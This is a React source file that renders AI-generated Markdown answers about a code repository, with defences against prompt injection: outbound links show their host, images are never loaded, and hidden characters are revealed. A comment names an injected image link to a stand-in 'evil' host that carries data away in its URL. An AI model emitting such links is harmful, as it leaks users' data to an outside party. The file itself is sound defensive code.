import { type ComponentPropsWithoutRef, createContext, type ReactNode, useContext } from 'react'
import ReactMarkdown, { type ExtraProps } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import { codePoint, highlight, splitHidden } from '../../lib/style/highlight'
import { decode, headingId } from '../../lib/url'
import type { Citation } from '../../types/repo/code'
import type { Repo } from '../../types/repo/repo'
import { type CiteTarget, parseCitation } from '../repo/sourceLinks'
import { CitationChip } from './CitationChip'
import { Mermaid } from './diagram/Mermaid'
import './source.css'

// The host of a link that leaves this site: generated text may carry a prompt-injected link. A "//host/…" link
// is relative in form, so each is read against this site, and only another origin counts.
function hostOf(href?: string) {
  try {
    const url = new URL(href ?? '', location.origin)
    return (url.protocol === 'http:' || url.protocol === 'https:') && url.origin !== location.origin ? url.host : ''
  } catch {
    return '' // not a URL
  }
}

// A link out of generated text: a new tab, with its host beside it unless the text is the address itself.
function Outbound({ href, children }: { href?: string; children: ReactNode }) {
  const host = hostOf(href)
  return (
    <a href={href} target="_blank" rel="noreferrer">
      {children}
      {host && children !== href && (
        <span data-link-host className="text-muted-foreground">
          {` (${host})`}
        </span>
      )}
    </a>
  )
}

type Hast = { type: string; tagName?: string; value?: string; properties?: Record<string, unknown>; children?: Hast[] }

const scopedHeadingId = (text: string, scope?: string) => (scope ? `${scope}-${headingId(text)}` : headingId(text))

function headingText(node: Hast): string {
  if (node.type === 'text') return node.value ?? ''
  if (node.tagName === 'img') return String(node.properties?.alt || node.properties?.src || '')
  return node.children?.map(headingText).join('') ?? ''
}

function nameFootnoteLabel(id: string) {
  const walk = (node: Hast) => {
    if (node.properties?.dataFootnoteRef === true) node.properties.ariaDescribedBy = [id]
    if (node.properties?.dataFootnotes === true) {
      const label = node.children?.find((child) => child.properties?.id === 'footnote-label')
      if (label?.properties) label.properties.id = id
    }
    node.children?.forEach(walk)
  }
  return walk
}

function nameHeadings(scope?: string) {
  if (!scope) return
  const used = new Set<string>()
  const walk = (node: Hast) => {
    if (node.tagName && /^h[1-6]$/.test(node.tagName) && !node.properties?.id) {
      const base = scopedHeadingId(headingText(node), scope)
      let id = base
      for (let n = 1; used.has(id); n++) id = `${base}-${n}`
      used.add(id)
      node.properties = { ...node.properties, id, tabIndex: -1 }
    }
    node.children?.forEach(walk)
  }
  return walk
}

/**
 * A rehype plugin: the hidden characters of prose and inline code get the marker highlight() gives those in code
 * blocks (left to it), so a direction control in generated text reorders nothing past it.
 */
function revealHidden() {
  const walk = (node: Hast) => {
    if (node.tagName === 'pre') return
    node.children = node.children?.flatMap((child): Hast[] => {
      if (child.type !== 'text') {
        walk(child)
        return [child]
      }
      return splitHidden(child.value ?? '').map((part, i) =>
        i % 2
          ? {
              type: 'element',
              tagName: 'span',
              properties: { className: ['hidden-char'], dataCp: codePoint(part) },
              children: [{ type: 'text', value: part }],
            }
          : { type: 'text', value: part },
      )
    })
  }
  return walk
}

// A mermaid block is drawn; revealHidden leaves the text of every block as written. Made once, here: a component
// made anew at each render is a new type to React, and the diagram would be drawn again from nothing each time.
function Pre({ node, children }: { node?: unknown; children?: ReactNode }) {
  const code = (node as Hast | undefined)?.children?.[0]
  const classes = code?.tagName === 'code' ? code.properties?.className : undefined
  if (Array.isArray(classes) && classes.includes('language-mermaid')) {
    return (
      <Mermaid
        code={(code?.children ?? [])
          .map((c) => c.value ?? '')
          .join('')
          .replace(/\n$/, '')}
      />
    )
  }
  return <pre>{children}</pre>
}

// What a link needs to become a citation chip. Link reads it from here, so it, like every component below, is made
// once: made anew at each render, a component is a new type to React, which would mount every link and chip again
// (a chip that opened the code drawer would be gone when focus goes back to it).
const Cites = createContext<{
  citations: Citation[]
  repo: Pick<Repo, 'url'>
  onCite: (c: CiteTarget) => void
  headingScope?: string
} | null>(null)

function Link({ node, href, children, ...props }: ComponentPropsWithoutRef<'a'> & ExtraProps) {
  const cites = useContext(Cites)
  if (
    href?.startsWith('#') &&
    (node?.properties.dataFootnoteRef === true || node?.properties.dataFootnoteBackref !== undefined)
  )
    return (
      <a {...props} href={href}>
        {children}
      </a>
    )
  const c = cites && parseCitation(href, cites.repo)
  // The model can write a link into the source itself; only one the citations hold was checked.
  if (c && cites.citations.some((v) => v.path === c.path && v.startLine === c.startLine && v.endLine === c.endLine)) {
    return <CitationChip {...c} onClick={() => cites.onCite(c)} />
  }
  // In-page: stays in this tab, scoped to the answer when it has its own headings.
  if (href?.startsWith('#'))
    return (
      <a href={href === '#' ? href : `#${scopedHeadingId(decode(href.slice(1)), cites?.headingScope)}`}>{children}</a>
    )
  return <Outbound href={href}>{children}</Outbound>
}

// Generated text never loads an image: its URL could carry data away (a prompt-injected ![](https://evil/?q=…)).
// It becomes a link instead, its host shown like any other's.
function Img({ src, alt }: { src?: unknown; alt?: string }) {
  return typeof src === 'string' && src ? <Outbound href={src}>{alt || src}</Outbound> : alt
}

// A table wider than the text scrolls in its own box; its cells wrap between words.
function Table({ children }: { children?: ReactNode }) {
  return (
    <div className="mb-[18px] overflow-x-auto print:overflow-visible">
      <table>{children}</table>
    </div>
  )
}

// A code block ends in a newline; inline code never holds one. Every block is highlighted, in a known language
// or not, so its hidden characters show; inline code had them marked by revealHidden.
function Code({ className, children }: { className?: string; children?: ReactNode }) {
  if (typeof children !== 'string' || !children.endsWith('\n')) return <code>{children}</code>
  const lang = /language-([\w.-]+)/.exec(className ?? '')?.[1] ?? ''
  return (
    // biome-ignore lint/security/noDangerouslySetInnerHtml: highlight() escapes the code and marks its hidden characters
    <code className="hljs" dangerouslySetInnerHTML={{ __html: highlight(children.slice(0, -1), lang) }} />
  )
}

const parts = { a: Link, img: Img, table: Table, pre: Pre, code: Code }

// The headings top takes the place of: those above it (an h3 under top h2 stays an h3).
const above = { h2: ['h1', 'h2'], h3: ['h1', 'h2'], h4: ['h1', 'h2', 'h3'], h5: ['h1', 'h2', 'h3', 'h4'] }

/**
 * Renders an answer or wiki page; links into repo's source that citations hold become citation chips. top is the
 * highest heading level the text may take, when the page puts a heading of its own above it (an answer's question).
 */
export function Markdown({
  text,
  citations,
  repo,
  onCite,
  top,
  headingScope,
  footnoteScope = headingScope,
}: {
  text: string
  citations: Citation[]
  repo: Pick<Repo, 'url'>
  onCite: (c: CiteTarget) => void
  top?: 'h2' | 'h3' | 'h4' | 'h5'
  headingScope?: string
  footnoteScope?: string
}) {
  const footnotePrefix = footnoteScope ? `user-content-${footnoteScope}-` : 'user-content-'
  return (
    <div className="markdown">
      <Cites value={{ citations, repo, onCite, headingScope }}>
        <ReactMarkdown
          remarkPlugins={[remarkGfm]}
          remarkRehypeOptions={{ clobberPrefix: footnotePrefix }}
          rehypePlugins={[
            [nameFootnoteLabel, `${footnotePrefix}footnote-label`],
            [nameHeadings, headingScope],
            revealHidden,
          ]}
          components={top ? { ...Object.fromEntries(above[top].map((h) => [h, top])), ...parts } : parts}
        >
          {text}
        </ReactMarkdown>
      </Cites>
    </div>
  )
}
